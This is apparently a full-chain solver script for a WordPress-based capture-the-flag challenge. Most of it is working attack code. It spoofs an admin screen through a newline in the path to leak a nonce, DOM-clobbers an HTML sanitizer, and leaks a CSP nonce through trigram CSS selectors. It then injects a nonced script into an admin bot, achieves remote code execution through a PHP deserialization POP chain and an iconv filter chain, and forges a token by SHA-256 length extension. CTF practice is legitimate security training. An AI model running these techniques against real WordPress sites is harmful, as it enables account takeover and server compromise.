#!/usr/bin/env python3
"""
Filtered Reality — full-chain solver.

Link 0 (foothold): log in as the public reading-room subscriber (archive_clerk). The bot only
renders records that have been "sealed" (queued) by the privileged Reviewer Desk. The seal
nonce is printed only on the Reviewer Desk admin screen — but WordPress derives the current
screen from PHP_SELF, so a subscriber requesting /wp-admin/index.php/x%0A/wp-admin/<screen-id>
(raw newline past a PATH_INFO break) spoofs $current_screen->id to the Reviewer Desk and the
seal nonce is leaked into the subscriber's dashboard. With it the subscriber may POST the
nonce-only admin-ajax `archive_seal_record` to queue any record for the Archivist.

Link 1 (the hard part) is a CSP-constrained client-side chain against the Archivist bot:
  a) The moderation page (/?archive_moderation=1) renders submitted "source" through a
     clobberable DOMParser sanitizer under a per-request nonce CSP (script-src 'nonce-X').
  b) We DOM-clobber the sanitizer (named `childNodes` inputs) to smuggle a <style> whose
     @import pulls a same-origin trigram-CSS payload. The <script nonce> attribute is
     nonce-hidden, but the per-request nonce is also exposed in a <meta content>, which is
     NOT nonce-hidden — so the CSS leaks it char-by-char (trigrams) to a same-origin sink.
  c) We reconstruct nonce X, then DOM-clobber again to smuggle an <iframe srcdoc> carrying
     <script nonce=X src=/?archive_raw=EXPLOIT> — which now executes in the admin context.

Links 2-4 (unchanged): the exploit JS scrapes the WP nonce, POSTs a base64 POP blob to
admin-ajax archive_process_record -> __wakeup -> in_array -> __toString -> WordPress-core
POP chain -> include($filePath) where $filePath is a php://filter iconv chain that
materialises a "keeper client" PHP payload (RCE). The RCE talks to the Keeper over a unix
socket; the exploit JS forges a `give_flag` token by SHA-256 length-extension and the flag
is written to a www-data-readable uploads/flag.log.

Helpers (same dir): filter_chain.py (iconv chain), build_blob.py (POP blob). Stdlib only.
"""
import argparse
import base64
import http.cookiejar
import itertools
import os
import re
import sys
import time
import urllib.parse
import urllib.request

from filter_chain import chain_for
from build_blob import build_blob

# --- the fixed "keeper client" RCE payload delivered via the filter chain --------------------
RCE_PHP = (
    '<?php '
    '$s=@stream_socket_client("unix:///run/keeper/keeper.sock",$e,$x,2);'
    '$r=$s?(fwrite($s,$_REQUEST["k"]."\\n")?trim((string)fread($s,4096)):"WERR"):"NOSOCK";'
    '$t=preg_replace("/[^a-zA-Z0-9]/","",(string)($_REQUEST["t"]??"out"));'
    '@file_put_contents("/var/www/html/wp-content/uploads/$t.log",$r);'
    '?>'
)

# --- the keeper-forge exploit, hosted same-origin and run with the leaked nonce --------------
# Runs inside an <iframe srcdoc> (same-origin as the moderation page). Reads the WP nonce from
# the parent, then drives the POP-chain RCE and forges the keeper token via SHA-256 length ext.
EXPLOIT_JS = r"""
(async () => {
  const log = (...a) => { try { console.log('[xss]', ...a); } catch(_){} };
  const sleep = ms => new Promise(r => setTimeout(r, ms));
  const BLOB = "__BLOB__";
  const TK = "__TK__";
  let nonce = "";
  try { nonce = parent.document.getElementById('archive_nonce').value; } catch (e) {}
  if (!nonce) {
    try { const h = await (await fetch('/?archive_moderation=1')).text();
          nonce = (h.match(/id="archive_nonce" value="([a-z0-9]+)"/) || [])[1] || ""; } catch (e) {}
  }
  const enc = new TextEncoder();
  const toHex = u8 => Array.from(u8).map(b => b.toString(16).padStart(2,'0')).join('');
  const K = new Uint32Array([
    0x428a2f98,0x71374491,0xb5c0fbcf,0xe9b5dba5,0x3956c25b,0x59f111f1,0x923f82a4,0xab1c5ed5,
    0xd807aa98,0x12835b01,0x243185be,0x550c7dc3,0x72be5d74,0x80deb1fe,0x9bdc06a7,0xc19bf174,
    0xe49b69c1,0xefbe4786,0x0fc19dc6,0x240ca1cc,0x2de92c6f,0x4a7484aa,0x5cb0a9dc,0x76f988da,
    0x983e5152,0xa831c66d,0xb00327c8,0xbf597fc7,0xc6e00bf3,0xd5a79147,0x06ca6351,0x14292967,
    0x27b70a85,0x2e1b2138,0x4d2c6dfc,0x53380d13,0x650a7354,0x766a0abb,0x81c2c92e,0x92722c85,
    0xa2bfe8a1,0xa81a664b,0xc24b8b70,0xc76c51a3,0xd192e819,0xd6990624,0xf40e3585,0x106aa070,
    0x19a4c116,0x1e376c08,0x2748774c,0x34b0bcb5,0x391c0cb3,0x4ed8aa4a,0x5b9cca4f,0x682e6ff3,
    0x748f82ee,0x78a5636f,0x84c87814,0x8cc70208,0x90befffa,0xa4506ceb,0xbef9a3f7,0xc67178f2]);
  const rr = (x,n) => (x>>>n)|(x<<(32-n));
  function compress(h, blk) {
    const w = new Uint32Array(64);
    for (let i=0;i<16;i++) w[i]=((blk[i*4]<<24)|(blk[i*4+1]<<16)|(blk[i*4+2]<<8)|blk[i*4+3])>>>0;
    for (let i=16;i<64;i++){
      const s0=rr(w[i-15],7)^rr(w[i-15],18)^(w[i-15]>>>3);
      const s1=rr(w[i-2],17)^rr(w[i-2],19)^(w[i-2]>>>10);
      w[i]=(w[i-16]+s0+w[i-7]+s1)>>>0;
    }
    let a=h[0],b=h[1],c=h[2],d=h[3],e=h[4],f=h[5],g=h[6],hh=h[7];
    for (let i=0;i<64;i++){
      const S1=rr(e,6)^rr(e,11)^rr(e,25), ch=(e&f)^((~e)&g);
      const t1=(hh+S1+ch+K[i]+w[i])>>>0;
      const S0=rr(a,2)^rr(a,13)^rr(a,22), mj=(a&b)^(a&c)^(b&c);
      const t2=(S0+mj)>>>0;
      hh=g; g=f; f=e; e=(d+t1)>>>0; d=c; c=b; b=a; a=(t1+t2)>>>0;
    }
    return [(h[0]+a)>>>0,(h[1]+b)>>>0,(h[2]+c)>>>0,(h[3]+d)>>>0,(h[4]+e)>>>0,(h[5]+f)>>>0,(h[6]+g)>>>0,(h[7]+hh)>>>0];
  }
  function mdpad(msgLen){
    const padLen=(((56-(msgLen+1))%64)+64)%64;
    const pad=new Uint8Array(1+padLen+8); pad[0]=0x80;
    const bits=msgLen*8, dv=new DataView(pad.buffer);
    dv.setUint32(1+padLen, Math.floor(bits/0x100000000)>>>0); dv.setUint32(1+padLen+4, bits>>>0);
    return pad;
  }
  function concat(){ let n=0; for(const a of arguments) n+=a.length; const o=new Uint8Array(n); let k=0; for(const a of arguments){o.set(a,k);k+=a.length;} return o; }
  function extend(origHex, origLen, append){
    const glue=mdpad(origLen);
    let h=[]; for(let i=0;i<8;i++) h.push(parseInt(origHex.substr(i*8,8),16)>>>0);
    const total=origLen+glue.length+append.length;
    const tail=concat(append, mdpad(total));
    for(let i=0;i<tail.length;i+=64) h=compress(h, tail.subarray(i,i+64));
    return {glue:glue, newsig:h.map(x=>('00000000'+(x>>>0).toString(16)).slice(-8)).join('')};
  }
  async function rce(k, t){
    const body = new URLSearchParams({action:'archive_process_record', _wpnonce:nonce, blob:BLOB, k:k, t:t});
    try { await fetch('/wp-admin/admin-ajax.php', {method:'POST', credentials:'include',
      headers:{'Content-Type':'application/x-www-form-urlencoded'}, body:body.toString()}); } catch(e){ log('post err', e&&e.message); }
    await sleep(250);
    try { return (await (await fetch('/wp-content/uploads/'+t+'.log',{cache:'no-store'})).text()).trim(); } catch(_){ return ''; }
  }
  try {
    if (!nonce) { log('no WP nonce'); return; }
    const cycle = await rce('CYCLE', TK+'cyc'); log('cycle', cycle);
    const benign = enc.encode('cycle='+cycle+';user=guest');
    const sig = await rce('SIGN '+toHex(benign), TK+'sig'); log('sig', sig);
    const append = enc.encode(';cmd=give_flag');
    for (let slen=0; slen<=48; slen++) {
      const r = extend(sig, slen+benign.length, append);
      const resp = await rce('FLAG '+toHex(concat(benign, r.glue, append))+' '+r.newsig, TK+'flag');
      if (resp && resp.indexOf('SEKAI{')>=0) { log('FLAG', resp); break; }
    }
  } catch (e) { log('exploit err', e && e.message); }
})();
"""

CHARSET = "0123456789abcdef"  # the cycle nonce is a 24-char hex string


def trigram_css(token):
    """CSS that leaks the <meta content> nonce char-by-char (start/end/trigram selectors).
    Exfiltrates to a per-run leak file so concurrent solvers don't mix."""
    leak = '/?archive_leak=1&tk=' + token
    out = ['meta[content]{display:block}']
    props = []
    for cs in itertools.product(CHARSET, repeat=2):
        s = ''.join(cs)
        out.append('meta[content^="%s"]{--s_%s:url(%s&S=%s)}' % (s, s, leak, s))
        out.append('meta[content$="%s"]{--e_%s:url(%s&E=%s)}' % (s, s, leak, s))
        props += ['var(--s_%s,none)' % s, 'var(--e_%s,none)' % s]
    for cs in itertools.product(CHARSET, repeat=3):
        s = ''.join(cs)
        out.append('meta[content*="%s"]{--m_%s:url(%s&M=%s)}' % (s, s, leak, s))
        props.append('var(--m_%s,none)' % s)
    out.append('meta[content]{background:%s}' % ','.join(props))
    return '\n'.join(out)


def reconstruct(starts, ends, matches):
    if not starts or not ends:
        return []
    cand = {next(iter(starts))}
    while len(next(iter(cand))) < 24:
        nc = set()
        for c in cand:
            for m in matches:
                if m[:2] == c[-2:]:
                    nc.add(c + m[2])
        if not nc:
            break
        cand = nc
    end = next(iter(ends))
    return [c for c in cand if c.endswith(end)]


def http_get(url):
    with urllib.request.urlopen(url, timeout=20) as r:
        return r.read().decode('utf-8', 'replace')


def http_post(base, fields):
    # Supports a binary `body` (the crafted SXG bytes) alongside text fields.
    parts = []
    for k, v in fields.items():
        kk = urllib.parse.quote_plus(str(k))
        if isinstance(v, (bytes, bytearray)):
            parts.append(kk + '=' + urllib.parse.quote_from_bytes(bytes(v), safe=''))
        else:
            parts.append(kk + '=' + urllib.parse.quote_plus(str(v)))
    req = urllib.request.Request(base + '/', data='&'.join(parts).encode())
    with urllib.request.urlopen(req, timeout=30) as r:
        return r.read().decode('utf-8', 'replace')


# --- SXG bootstrap: a crafted invalid Signed-HTTP-Exchange whose fallback URL is the https
#     moderation page. The bot's top-level /?render navigation (Accept ends in signed-exchange)
#     parses this as SXG, fails, and fallback-redirects to the https moderation page (sxg-free
#     Accept) — the only way to render it. Layout: magic(8) | fallbackUrlLen(2 BE)@8 | url@10.
SXG_FALLBACK = 'https://127.0.0.1:1338/?archive_moderation=1'


def sxg_body(fallback=SXG_FALLBACK):
    fb = fallback.encode()
    return b'sxg1-b3\x00' + bytes([(len(fb) >> 8) & 0xff, len(fb) & 0xff]) + fb + b'\x00' * 64


# --- Link 0: the public reading-room subscriber (handed to every team) -----------------------
CLERK_USER = 'archive_clerk'
CLERK_PASS = 'ArchiveClerk!2026'
# Spoof $current_screen->id to the Reviewer Desk past a %0A (raw newline) PATH_INFO break, so the
# admin_enqueue_scripts seal handler fires for a mere subscriber and leaks the seal nonce.
SEAL_SCREEN_PATH = '/wp-admin/index.php/x%0A/wp-admin/toplevel_page_archive-desk'


class Clerk:
    """Subscriber session: leaks the reviewer's seal (Stututu screen-id spoof) and uses the
    nonce-only admin-ajax `archive_seal_record` to queue records for the Archivist to render."""

    def __init__(self, base):
        self.base = base
        self.opener = urllib.request.build_opener(
            urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.seal = ''

    def _open(self, path, data=None):
        req = urllib.request.Request(self.base + path, data=data)
        with self.opener.open(req, timeout=20) as r:
            return r.read().decode('utf-8', 'replace')

    def login(self):
        self._open('/wp-login.php')  # prime wordpress_test_cookie
        body = urllib.parse.urlencode({
            'log': CLERK_USER, 'pwd': CLERK_PASS, 'wp-submit': 'Log In',
            'redirect_to': self.base + '/wp-admin/', 'testcookie': '1'}).encode()
        self._open('/wp-login.php', body)

    def leak_seal(self):
        html = self._open(SEAL_SCREEN_PATH)
        m = re.search(r'id="seal" value="([a-z0-9]+)"', html)
        self.seal = m.group(1) if m else ''
        return self.seal

    def seal_record(self, ref):
        body = urllib.parse.urlencode({
            'action': 'archive_seal_record', '_wpnonce': self.seal, 'ref': ref}).encode()
        try:
            self._open('/wp-admin/admin-ajax.php', body)
        except Exception:
            pass


def clob(inner):
    """DOM-clobbering wrapper: shadow `childNodes` so the sanitizer skips `inner`."""
    return ('<form><input name="childNodes"><input name="childNodes">' + inner + '</form>')


def fallback_for(ref):
    return SXG_FALLBACK + '&ref=' + ref


def solve(base):
    # Per-run token: unique refs + a private leak/flag file so concurrent teams never collide.
    token = 'fr' + base64.b16encode(os.urandom(4)).decode().lower()
    r_css, r_exp, r_leak, r_go = token + 'c', token + 'e', token + 'l', token + 'g'

    blob = base64.b64encode(build_blob(chain_for(RCE_PHP))).decode()
    exploit = EXPLOIT_JS.replace('__BLOB__', blob).replace('__TK__', token)

    # --- Link 0: subscriber foothold -> leak the reviewer's seal (Stututu screen spoof) ---
    clerk = Clerk(base)
    clerk.login()
    if not clerk.leak_seal():
        print('[!] failed to leak the reviewer seal (Link 0)')
        return None
    print(f'[+] reviewer seal: {clerk.seal}')

    print(f'[*] hosting payloads (run token {token})')
    http_get(base + '/?archive_leak=reset&tk=' + token)
    http_post(base, {'archive_submit': '1', 'ref': r_css, 'title': 'c', 'body': trigram_css(token), 'source': ''})
    http_post(base, {'archive_submit': '1', 'ref': r_exp, 'title': 'e', 'body': exploit, 'source': ''})

    # --- Phase 1: file the leak record and report it, then recover the nonce ---
    http_post(base, {'archive_submit': '1', 'ref': r_leak, 'title': 'l', 'body': sxg_body(fallback_for(r_leak)),
              'source': clob("<style>@import url('/?archive_raw=" + r_css + "&fmt=css')</style>")})
    clerk.seal_record(r_leak)

    print('[*] waiting for the Archivist to render the leak record + the CSS to leak the nonce...')
    S, E, M = set(), set(), set()
    candidates = []
    prev_m, stable = -1, 0
    deadline = time.time() + 200
    while time.time() < deadline:
        time.sleep(5)
        try:
            log = http_get(base + '/wp-content/uploads/leak_' + token + '.log')
        except Exception:
            log = ''
        for q in log.splitlines():
            d = urllib.parse.parse_qs(q)
            S |= set(d.get('S', []))
            E |= set(d.get('E', []))
            M |= set(d.get('M', []))
        print(f'    leak: S={len(S)} E={len(E)} M={len(M)}')
        if S and E and len(M) >= 18:
            # Wait for the trigram set to settle, then keep every reconstruction (the leak can be
            # ambiguous when a digram repeats), and inject all candidates.
            stable = stable + 1 if len(M) == prev_m else 0
            prev_m = len(M)
            if stable >= 2:
                candidates = reconstruct(S, E, M)
                if candidates:
                    break
    if not candidates:
        candidates = reconstruct(S, E, M)
    if not candidates:
        print('[!] failed to recover the CSP nonce')
        return None
    print(f'[+] CSP nonce candidate(s): {candidates[:8]}')

    # --- Phase 2: file an inject record per candidate; only the correct nonce's script runs ---
    flagfile = base + '/wp-content/uploads/' + token + 'flag.log'
    for i, cand in enumerate(candidates[:8]):
        rg = r_go + str(i)
        http_post(base, {'archive_submit': '1', 'ref': rg, 'title': 'g', 'body': sxg_body(fallback_for(rg)),
                  'source': clob(f'<iframe srcdoc="<script nonce={cand} src=/?archive_raw={r_exp}></script>"></iframe>')})
        clerk.seal_record(rg)

    print(f'[*] injected {min(len(candidates), 8)} candidate(s); waiting for the Archivist to fire the exploit...')
    deadline = time.time() + 200
    while time.time() < deadline:
        try:
            out = http_get(flagfile)
            if 'SEKAI{' in out:
                return out.strip()
        except Exception:
            pass
        time.sleep(5)
        print('    ...waiting for the flag')
    return None


def main():
    ap = argparse.ArgumentParser(description='Filtered Reality solver')
    ap.add_argument('--url', default='http://127.0.0.1:4000')
    ap.add_argument('--debug', action='store_true')
    args = ap.parse_args()

    flag = solve(args.url)
    if flag:
        print(f'\n[+] Flag: {flag}')
        sys.exit(0)
    print('\n[!] no flag recovered')
    sys.exit(1)


if __name__ == '__main__':
    main()
